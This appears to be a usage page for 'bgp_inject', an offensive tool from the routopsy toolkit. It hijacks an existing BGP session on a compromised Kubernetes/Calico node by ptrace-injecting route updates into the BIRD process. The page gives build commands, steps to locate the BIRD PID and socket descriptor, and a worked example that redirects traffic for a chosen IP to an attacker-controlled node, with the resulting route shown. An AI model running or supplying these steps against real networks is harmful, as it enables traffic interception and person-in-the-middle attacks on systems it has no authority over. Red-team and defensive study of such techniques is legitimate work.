# BGP Inject (Kubernetes / Calico)

`bgp_inject` is a **separate C tool** under [`bgp_inject/`](https://github.com/sensepost/routopsy/tree/master/bgp_inject),
for a different scenario from the main toolkit's BGP support:

| | How you attack | Prerequisite |
|---|---|---|
| **Toolkit `--protocol bgp`** | Stand up your own BGP speaker and peer with a victim router to inject routes over the session. | On-link; the victim will peer with you (explicit neighbour or permissive listen-range). See [DRP usage](DRP-Usage#inject) and, for CNI clusters, [Kubernetes BGP](Kubernetes-BGP). |
| **`bgp_inject` (this page)** | Inject routes into a node's *existing* BGP process via `ptrace`, by writing to its live BGP socket. | **Code execution on the node** (e.g. a compromised Kubernetes node running Calico/BIRD). |

Use `bgp_inject` when you already control a Calico node and want to hijack the
BGP session it already has, rather than bringing up a new peer.

## Build

```bash
git clone https://github.com/sensepost/routopsy
cd routopsy/bgp_inject
make
```

## Usage

```
sudo ./bin/socket_send <redirect_to_ip> <pitm_ip> <bird_PID> <FD>
```

- `<redirect_to_ip>` — the node you control, where traffic should be redirected.
- `<pitm_ip>` — the destination whose traffic you want to capture.
- `<bird_PID>` / `<FD>` — the BIRD process and the file descriptor of the BGP
  session to inject into (found below).

### Find the BIRD PID

```bash
ps aux | grep bird
```
```
root  17489  ... bird -R -s /var/run/calico/bird.ctl -d -c /etc/calico/confd/config/bird.cfg
```
Here the PID is `17489`.

### Find the session file descriptor

```bash
sudo lsof -p 17489
```
```
bird 17489 root 8u IPv4 47163 0t0 TCP 192.168.1.66:57363->192.168.1.65:bgp (ESTABLISHED)
bird 17489 root 9u IPv4 173092 0t0 TCP 192.168.1.66:bgp->192.168.1.80:44947 (ESTABLISHED)
```
FDs `8` and `9` are established BGP sessions to `192.168.1.65` and
`192.168.1.80`. Pick the FD for the peer you want to inject the update toward.

### Example

To have traffic for `8.8.8.8` routed to the node you control (`192.168.1.66`)
via the session on FD `9`:

```bash
sudo ./bin/socket_send 192.168.1.66 8.8.8.8 17489 9
```

A successful injection adds a route on the targeted node:

```
8.8.8.8  192.168.1.66  255.255.255.255  UGH  0  0  0  enp0s3
```
